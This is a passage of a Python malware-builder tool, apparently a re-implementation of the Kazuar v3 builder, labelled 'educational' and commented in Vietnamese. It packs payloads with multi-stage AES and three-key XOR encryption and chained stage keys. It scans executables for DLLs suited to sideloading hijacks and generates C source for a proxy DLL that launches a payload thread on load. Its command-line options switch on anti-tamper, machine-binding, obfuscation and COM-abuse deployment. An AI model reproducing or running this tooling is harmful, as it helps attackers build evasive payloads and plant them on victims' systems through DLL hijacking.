        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        if verbose:
            print(f"  [+] Native XOR removed: keys=({xor_k1}, {xor_k2}, {xor_k3})")

    decrypted = decrypt_payload(encrypted, effective_seed)
    if len(decrypted) != original_size:
        print(f"  [!] Size mismatch: expected {original_size}, got {len(decrypted)}")
    return decrypted


# Multi-stage encrypt with random key per stage

def gen_random_key() -> bytes:
    return os.urandom(32)


def gen_random_iv() -> bytes:
    return os.urandom(16)


def encrypt_stage_random_key(plaintext: bytes,
                             compress: bool = True) -> tuple[bytes, bytes, bytes]:
    """Encrypt 1 stage voi random key/iv. Returns (ciphertext, key, iv)."""
    key = gen_random_key()
    iv = gen_random_iv()

    if compress:
        data = zlib.compress(plaintext, level=9)[2:-4]
    else:
        data = plaintext

    encrypted = aes_cbc_encrypt(data, key, iv)
    return encrypted, key, iv


def decrypt_stage_random_key(ciphertext: bytes, key: bytes, iv: bytes,
                             compressed: bool = True) -> bytes:
    decrypted = aes_cbc_decrypt(ciphertext, key, iv)
    if compressed:
        decrypted = zlib.decompress(decrypted, -15)
    return decrypted


STAGE_MAGIC = b"KZ3S"


def build_multistage_independent(stage_files: list[str],
                                 output_dir: str) -> dict:
    """Encrypt stages doc lap, moi stage random key rieng -> manifest.json."""
    os.makedirs(output_dir, exist_ok=True)
    manifest = {"version": 1, "mode": "independent", "stages": []}

    for i, stage_file in enumerate(stage_files):
        with open(stage_file, "rb") as f:
            plaintext = f.read()

        encrypted, key, iv = encrypt_stage_random_key(plaintext)

        stage_name = f"stage_{i}.enc"
        stage_path = os.path.join(output_dir, stage_name)
        with open(stage_path, "wb") as f:
            f.write(encrypted)

        manifest["stages"].append({
            "index": i,
            "original_name": os.path.basename(stage_file),
            "original_size": len(plaintext),
            "encrypted_file": stage_name,
            "key": key.hex(),
            "iv": iv.hex(),
            "sha256": hashlib.sha256(plaintext).hexdigest(),
        })

        print(f"  [+] Stage {i}: {os.path.basename(stage_file)} "
              f"({len(plaintext)} -> {len(encrypted)} bytes)")
        print(f"      Key: {key.hex()[:16]}...")
        print(f"      IV:  {iv.hex()}")

    manifest_path = os.path.join(output_dir, "manifest.json")
    with open(manifest_path, "w") as f:
        json.dump(manifest, f, indent=2)

    print(f"\n  [+] Manifest saved: {manifest_path}")
    return manifest


def build_multistage_chained(stage_files: list[str],
                             output_dir: str) -> dict:
    """Chain encrypt: key cua stage N+1 nhung vao stage N."""
    os.makedirs(output_dir, exist_ok=True)
    stages_data = []

    for stage_file in stage_files:
        with open(stage_file, "rb") as f:
            stages_data.append(f.read())

    keys = [gen_random_key() for _ in stages_data]
    ivs = [gen_random_iv() for _ in stages_data]

    for i in range(len(stages_data) - 1, -1, -1):
        payload = stages_data[i]

        if i < len(stages_data) - 1:
            next_key_iv = keys[i + 1] + ivs[i + 1]
            payload = payload + struct.pack("<I", len(stages_data[i])) + next_key_iv

        compressed = zlib.compress(payload, level=9)[2:-4]
        encrypted = aes_cbc_encrypt(compressed, keys[i], ivs[i])

        stage_name = f"stage_{i}.enc"
        stage_path = os.path.join(output_dir, stage_name)
        with open(stage_path, "wb") as f:
            f.write(encrypted)

        print(f"  [+] Stage {i}: {os.path.basename(stage_files[i])} "
              f"({len(stages_data[i])} bytes) -> chained")

    manifest = {
        "version": 1,
        "mode": "chained",
        "entry_key": keys[0].hex(),
        "entry_iv": ivs[0].hex(),
        "stages": [
            {"index": i, "original_name": os.path.basename(stage_files[i]),
             "encrypted_file": f"stage_{i}.enc"}
            for i in range(len(stages_data))
        ]
    }

    manifest_path = os.path.join(output_dir, "manifest.json")
    with open(manifest_path, "w") as f:
        json.dump(manifest, f, indent=2)

    print(f"\n  [+] Chain encrypted. Entry key: {keys[0].hex()[:16]}...")
    print(f"  [+] Manifest saved: {manifest_path}")
    return manifest


def extract_multistage(input_dir: str, output_dir: str) -> None:
    manifest_path = os.path.join(input_dir, "manifest.json")
    with open(manifest_path, "r") as f:
        manifest = json.load(f)

    os.makedirs(output_dir, exist_ok=True)

    if manifest["mode"] == "independent":
        for stage_info in manifest["stages"]:
            stage_path = os.path.join(input_dir, stage_info["encrypted_file"])
            with open(stage_path, "rb") as f:
                stage_data = f.read()

            key = bytes.fromhex(stage_info["key"])
            iv = bytes.fromhex(stage_info["iv"])
            decrypted = decrypt_stage_random_key(stage_data, key, iv)

            actual_hash = hashlib.sha256(decrypted).hexdigest()
            status = "OK" if actual_hash == stage_info["sha256"] else "FAILED"
            print(f"  [+] Stage {stage_info['index']}: integrity {status}")

            out_path = os.path.join(output_dir, stage_info["original_name"])
            with open(out_path, "wb") as f:
                f.write(decrypted)

    elif manifest["mode"] == "chained":
        key = bytes.fromhex(manifest["entry_key"])
        iv = bytes.fromhex(manifest["entry_iv"])

        for i, stage_info in enumerate(manifest["stages"]):
            stage_path = os.path.join(input_dir, stage_info["encrypted_file"])
            with open(stage_path, "rb") as f:
                stage_data = f.read()

            decrypted = decrypt_stage_random_key(stage_data, key, iv)

            if i < len(manifest["stages"]) - 1:
                original_size = struct.unpack("<I", decrypted[-(48 + 4):-48])[0]
                next_key_iv = decrypted[-48:]
                key = next_key_iv[:32]
                iv = next_key_iv[32:]
                decrypted = decrypted[:original_size]

            out_path = os.path.join(output_dir, stage_info["original_name"])
            with open(out_path, "wb") as f:
                f.write(decrypted)
            print(f"  [+] Stage {i}: decrypted -> {out_path} ({len(decrypted)} bytes)")


# DLL Hijack Analysis

KNOWN_DLLS = {
    "kernel32.dll", "kernelbase.dll", "ntdll.dll",
    "advapi32.dll", "clbcatq.dll", "combase.dll",
    "comdlg32.dll", "coml2.dll", "difxapi.dll",
    "gdi32.dll", "gdiplus.dll", "imagehlp.dll",
    "imm32.dll", "msctf.dll", "msvcrt.dll",
    "normaliz.dll", "nsi.dll", "ole32.dll",
    "oleaut32.dll", "psapi.dll", "rpcrt4.dll",
    "sechost.dll", "setupapi.dll", "shell32.dll",
    "shcore.dll", "shlwapi.dll", "user32.dll",
    "wldap32.dll", "wow64cpu.dll", "ws2_32.dll",
}

COMMONLY_HIJACKED = {
    "version.dll", "winmm.dll", "dbghelp.dll",
    "dwmapi.dll", "cryptsp.dll", "cryptbase.dll",
    "profapi.dll", "sspicli.dll", "wintrust.dll",
    "userenv.dll", "mpr.dll", "msimg32.dll",
}


def analyze_pe_imports(filepath: str) -> dict:
    """Parse PE imports — minimal PE parser, no external deps."""
    with open(filepath, "rb") as f:
        data = f.read()

    if data[:2] != b"MZ":
        raise ValueError("Not a valid PE file (missing MZ header)")

    pe_offset = struct.unpack_from("<I", data, 0x3C)[0]
    if data[pe_offset:pe_offset+4] != b"PE\x00\x00":
        raise ValueError("Not a valid PE file (missing PE signature)")

    machine = struct.unpack_from("<H", data, pe_offset + 4)[0]
    is_64bit = machine == 0x8664
    characteristics = struct.unpack_from("<H", data, pe_offset + 22)[0]
    is_dll = bool(characteristics & 0x2000)

    opt_offset = pe_offset + 24
    opt_magic = struct.unpack_from("<H", data, opt_offset)[0]

    if opt_magic == 0x20b:  # PE32+
        import_rva = struct.unpack_from("<I", data, opt_offset + 120)[0]
        num_rva = struct.unpack_from("<I", data, opt_offset + 108)[0]
        sec_size = struct.unpack_from("<I", data, opt_offset + 148)[0] if num_rva > 4 else 0
        sections_offset = opt_offset + 240
    else:  # PE32
        import_rva = struct.unpack_from("<I", data, opt_offset + 104)[0]
        num_rva = struct.unpack_from("<I", data, opt_offset + 92)[0]
        sec_size = struct.unpack_from("<I", data, opt_offset + 132)[0] if num_rva > 4 else 0
        sections_offset = opt_offset + 224

    num_sections = struct.unpack_from("<H", data, pe_offset + 6)[0]
    sections = []
    for i in range(num_sections):
        s_off = sections_offset + i * 40
        s_vaddr = struct.unpack_from("<I", data, s_off + 12)[0]
        s_vsize = struct.unpack_from("<I", data, s_off + 8)[0]
        s_rawptr = struct.unpack_from("<I", data, s_off + 20)[0]
        sections.append((s_vaddr, s_vsize, s_rawptr))

    def rva_to_offset(rva):
        for s_vaddr, s_vsize, s_rawptr in sections:
            if s_vaddr <= rva < s_vaddr + s_vsize:
                return rva - s_vaddr + s_rawptr
        return None

    imports = []
    import_details = {}
    if import_rva > 0:
        imp_offset = rva_to_offset(import_rva)
        if imp_offset:
            idx = 0
            while True:
                entry_off = imp_offset + idx * 20
                if entry_off + 20 > len(data):
                    break
                name_rva = struct.unpack_from("<I", data, entry_off + 12)[0]
                if name_rva == 0:
                    break
                name_offset = rva_to_offset(name_rva)
                if name_offset and name_offset < len(data):
                    end = data.index(b"\x00", name_offset)
                    dll_name = data[name_offset:end].decode("ascii", errors="replace")
                    imports.append(dll_name)

                    ilt_rva = struct.unpack_from("<I", data, entry_off)[0]
                    functions = []
                    if ilt_rva > 0:
                        ilt_off = rva_to_offset(ilt_rva)
                        if ilt_off:
                            f_idx = 0
                            entry_size = 8 if is_64bit else 4
                            while True:
                                f_off = ilt_off + f_idx * entry_size
                                if f_off + entry_size > len(data):
                                    break
                                thunk = struct.unpack_from(
                                    "<Q" if is_64bit else "<I", data, f_off)[0]
                                if thunk == 0:
                                    break
                                ordinal_flag = 1 << (63 if is_64bit else 31)
                                if thunk & ordinal_flag:
                                    functions.append(f"Ordinal_{thunk & 0xFFFF}")
                                else:
                                    hint_off = rva_to_offset(thunk & 0x7FFFFFFF)
                                    if hint_off and hint_off + 2 < len(data):
                                        try:
                                            fname_end = data.index(b"\x00", hint_off + 2)
                                            functions.append(data[hint_off+2:fname_end].decode(
                                                "ascii", errors="replace"))
                                        except (ValueError, UnicodeDecodeError):
                                            pass
                                f_idx += 1
                    import_details[dll_name] = functions
                idx += 1

    return {
        "filename": os.path.basename(filepath),
        "is_exe": not is_dll,
        "is_64bit": is_64bit,
        "is_signed": sec_size > 0,
        "imports": imports,
        "import_details": import_details,
    }


def analyze_hijack_candidates(pe_info: dict) -> list[dict]:
    candidates = []
    for dll_name in pe_info["imports"]:
        dll_lower = dll_name.lower()
        is_known = dll_lower in KNOWN_DLLS
        is_common = dll_lower in COMMONLY_HIJACKED
        functions = pe_info["import_details"].get(dll_name, [])

        if is_known:
            risk = "none"
            note = "KnownDLL — KHONG the hijack"
        elif is_common:
            risk = "high"
            note = "Thuong bi hijack trong thuc te"
        elif dll_lower.startswith("api-ms-") or dll_lower.startswith("ext-ms-"):
            risk = "low"
            note = "API Set — kho hijack"
        else:
            risk = "medium"
            note = "Co the hijack neu DLL khong trong System32"

        candidates.append({
            "dll": dll_name,
            "risk": risk,
            "is_known_dll": is_known,
            "functions_count": len(functions),
            "functions": functions[:10],
            "note": note,
        })
    return candidates


def print_hijack_analysis(filepath: str) -> None:
    pe_info = analyze_pe_imports(filepath)
    candidates = analyze_hijack_candidates(pe_info)

    print(f"\n  DLL HIJACK ANALYSIS: {pe_info['filename']}")
    print(f"  {'='*50}")
    print(f"  Type:   {'EXE' if pe_info['is_exe'] else 'DLL'}")
    print(f"  Arch:   {'x64' if pe_info['is_64bit'] else 'x86'}")
    print(f"  Signed: {'Yes' if pe_info['is_signed'] else 'No'}")
    print(f"  Imports: {len(pe_info['imports'])} DLLs")

    high = [c for c in candidates if c["risk"] == "high"]
    medium = [c for c in candidates if c["risk"] == "medium"]

    if high:
        print(f"\n  --- HIGH RISK (nen thu truoc) ---")
        for c in high:
            print(f"  [{c['dll']}] {c['functions_count']} functions — {c['note']}")
    if medium:
        print(f"\n  --- MEDIUM RISK ---")
        for c in medium:
            print(f"  [{c['dll']}] {c['functions_count']} functions — {c['note']}")

    print(f"\n  --- So sanh voi Kazuar v3 ---")
    print(f"  Kazuar: HP FutureSmart + hpbprndiLOC.dll (vendor co chu ky)")
    print(f"  EXE nay: {pe_info['filename']} — ", end="")
    if pe_info["is_signed"]:
        print("co chu ky -> phu hop cho DLL sideloading")
    else:
        print("khong co chu ky -> can can nhac")

    return candidates


def generate_proxy_skeleton(dll_name: str, functions: list[str],
                            output_path: str) -> None:
    dll_base = os.path.splitext(dll_name)[0]

    lines = [
        f"// Proxy DLL skeleton for {dll_name}",
        f"// Generated by Kazuar v3 Builder",
        "",
        "#include <windows.h>",
        "",
        f"static HMODULE hOrigDll = NULL;",
        "",
    ]

    for func in functions:
        if func.startswith("Ordinal_"):
            lines.append(f'#pragma comment(linker, "/export:{func}='
                         f'{dll_base}_orig.{func},NONAME")')
        else:
            lines.append(f'#pragma comment(linker, "/export:{func}='
                         f'{dll_base}_orig.{func}")')

    lines.extend([
        "",
        "static void ExecutePayload(void) {",
        "    // TODO: Decrypt + load stage tiep theo",
        "    // 1. Doc encrypted payload tu resource hoac file",
        "    // 2. XOR decrypt (native_xor_three_key)",
        "    // 3. AES-256-CBC decrypt",
        "    // 4. Inflate (decompress)",
        "    // 5. Load .NET assembly vao memory",
        "}",
        "",
        "BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {",
        "    if (reason == DLL_PROCESS_ATTACH) {",
        "        DisableThreadLibraryCalls(hModule);",
        f'        hOrigDll = LoadLibraryA("{dll_base}_orig.dll");',
        "        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)ExecutePayload,",
        "                     NULL, 0, NULL);",
        "    } else if (reason == DLL_PROCESS_DETACH) {",
        "        if (hOrigDll) FreeLibrary(hOrigDll);",
        "    }",
        "    return TRUE;",
        "}",
    ])

    with open(output_path, "w") as f:
        f.write("\n".join(lines))
    print(f"  [+] Proxy skeleton: {output_path}")
    print(f"      Functions forwarded: {len(functions)}")
    print(f"      Rename: {dll_name} -> {dll_base}_orig.dll")


# CLI

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — Educational Re-implementation (Yeu cau 2)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Vi du:
  # Encrypt co ban (chi AES-256-CBC):
  python kazuar_builder.py build -i payload.bin -o packed.bin --seed "2337973361"

  # Bat tat ca evasion (3 nhom):
  python kazuar_builder.py build -i payload.bin -o packed.bin --evasion enable

  # Bat tung nhom rieng le:
  python kazuar_builder.py build -i payload.bin -o packed.bin --protection enable --native-layer enable

  # Decrypt:
  python kazuar_builder.py build -i packed.bin -o unpacked.bin -m decrypt --seed "2337973361"

  # Multi-stage (random key per stage):
  python kazuar_builder.py multistage -i s0.bin s1.bin s2.bin -o encrypted/ --chain

  # DLL hijack analysis:
  python kazuar_builder.py hijack -i target.exe"""
    )

    sub = parser.add_subparsers(dest="command")

    build_cmd = sub.add_parser("build", help="Encrypt/decrypt payload voi evasion flags")
    build_cmd.add_argument("-i", "--input", required=True)
    build_cmd.add_argument("-o", "--output", required=True)
    build_cmd.add_argument("-s", "--seed", default="2337973361")
    build_cmd.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")
    build_cmd.add_argument("--evasion", choices=["enable", "disable"],
                           help="Bat/tat TAT CA evasion (3 nhom cung luc)")
    build_cmd.add_argument("--protection", choices=["enable", "disable"], default="disable",
                           help="Lop bao ve .NET Loader: anti-tamper + machine-binding + string-obfuscation + header XOR")
    build_cmd.add_argument("--native-layer", choices=["enable", "disable"], default="disable",
                           help="Lop XOR Stage 0 (giong hpbprndiLOC.dll): three-key running XOR boc ngoai AES")
    build_cmd.add_argument("--deployment", choices=["enable", "disable"], default="disable",
                           help="Trien khai: tao proxy DLL (C source) + COM deploy (PS1) + loader (Python)")
    build_cmd.add_argument("--hijack-dll", default="version.dll",
                           help="DLL target cho sideloading (default: version.dll)")
    build_cmd.add_argument("--deploy-path", default=None,
                           help="Deploy path cho COM abuse script")
    build_cmd.add_argument("--entry-class", default="KazuarPayload.Loader",
                           help="Entry class cho thread execution")
    build_cmd.add_argument("--entry-method", default="Execute",
                           help="Entry method cho thread execution")

    ms_cmd = sub.add_parser("multistage",
                            help="Encrypt/decrypt nhieu stage voi random key")
    ms_cmd.add_argument("-i", "--input", nargs="+", required=True,
                        help="Cac file stage (encrypt) hoac thu muc (decrypt)")
    ms_cmd.add_argument("-o", "--output", required=True, help="Thu muc output")
    ms_cmd.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")
    ms_cmd.add_argument("--chain", action="store_true",
                        help="Encrypt theo chuoi (key stage N+1 nam trong stage N)")

    hj_cmd = sub.add_parser("hijack",
                            help="Phan tich DLL hijack cho EXE")
    hj_cmd.add_argument("-i", "--input", required=True, help="PE file (EXE hoac DLL)")
    hj_cmd.add_argument("--proxy", help="Tao proxy DLL skeleton (output C file)")

    args = parser.parse_args()

    if args.command is None:
        if "-i" in sys.argv and "-o" in sys.argv:
            sys.argv.insert(1, "build")
            args = parser.parse_args()
        else:
            parser.print_help()
            return

    if args.command == "build":
        _handle_build(args)

    elif args.command == "multistage":
        _handle_multistage(args)

    elif args.command == "hijack":
        _handle_hijack(args)


def _handle_build(args):
    protection = args.protection == "enable"
    native_layer = args.native_layer == "enable"
    deployment = args.deployment == "enable"

    if args.evasion:
        flag = args.evasion == "enable"
        protection = native_layer = deployment = flag

    # --protection = anti-tamper + machine-binding + string-obfuscation + xor-obfuscation
    xor_obf = anti_tamp = machine_bind = string_obf = protection
    # --native-layer = native XOR three-key (Stage 0)
    native_xor = native_layer
    # --deployment = dll-sideloading + com-abuse + thread-execution
    dll_sideload = com_abuse = thread_exec = deployment

    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay: {args.input}")
        sys.exit(1)

    with open(args.input, "rb") as f:
        input_data = f.read()

    print(f"[*] Mode: {args.mode}")
    print(f"[*] Input: {args.input} ({len(input_data)} bytes)")
    print(f"[*] Seed: \"{args.seed}\"")
    print(f"[*] Evasion:")
    print(f"      --protection   {'ON' if protection else 'OFF'}  (anti-tamper, machine-binding, string-obfuscation, header XOR)")
    print(f"      --native-layer {'ON' if native_layer else 'OFF'}  (three-key running XOR — Stage 0)")
    print(f"      --deployment   {'ON' if deployment else 'OFF'}  (DLL proxy, COM deploy, thread loader)")
    print()

    if args.mode == "encrypt":
        output_dir = os.path.dirname(os.path.abspath(args.output)) or "."
        output_data, generated_files = build_payload(
            input_data, args.seed,
            output_dir=output_dir,
            xor_obfuscation=xor_obf, anti_tamper=anti_tamp,
            machine_binding=machine_bind, string_obfuscation=string_obf,
            native_xor=native_xor, dll_sideloading=dll_sideload,
            com_abuse=com_abuse, thread_execution=thread_exec,
            hijack_dll=args.hijack_dll,
            deploy_path=args.deploy_path,
            entry_class=args.entry_class,
            entry_method=args.entry_method,
        )

        with open(args.output, "wb") as f:
            f.write(output_data)

        ratio = len(output_data) / len(input_data) * 100 if input_data else 0
        print(f"\n[+] Encrypted: {len(input_data)} -> {len(output_data)} bytes ({ratio:.1f}%)")
        print(f"[+] Saved: {args.output}")
        if generated_files:
            print(f"\n[+] Generated artifacts:")
            for gf in generated_files:
                print(f"      {gf}")
    else:
        output_data = extract_payload(input_data, args.seed, machine_binding=protection)
        with open(args.output, "wb") as f:
            f.write(output_data)
        print(f"\n[+] Decrypted: {len(input_data)} -> {len(output_data)} bytes")
        print(f"[+] Saved: {args.output}")


def _handle_multistage(args):
    if args.mode == "encrypt":
        for f in args.input:
            if not os.path.isfile(f):
                print(f"[!] Khong tim thay: {f}")
                sys.exit(1)

        print(f"[*] Multi-stage encrypt: {len(args.input)} stages")
        print(f"[*] Mode: {'chained' if args.chain else 'independent'}")
        print()

        if args.chain:
            build_multistage_chained(args.input, args.output)
        else:
            build_multistage_independent(args.input, args.output)
    else:
        input_dir = args.input[0]
        if not os.path.isdir(input_dir):
            print(f"[!] Khong tim thay thu muc: {input_dir}")
            sys.exit(1)
        print(f"[*] Multi-stage decrypt: {input_dir}")
        print()
        extract_multistage(input_dir, args.output)


def _handle_hijack(args):
    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay: {args.input}")
        sys.exit(1)

    if args.proxy:
        pe_info = analyze_pe_imports(args.input)
        exports = []
        for dll, funcs in pe_info["import_details"].items():
            exports.extend(funcs)
        if not exports:
            print(f"[!] Khong tim thay functions de proxy")
            print(f"[*] Thu analyze EXE truoc: python kazuar_builder.py hijack -i target.exe")
            sys.exit(1)
        generate_proxy_skeleton(os.path.basename(args.input), exports, args.proxy)
    else:
        print(f"[*] Analyzing: {args.input}")
        print_hijack_analysis(args.input)


if __name__ == "__main__":
    main()
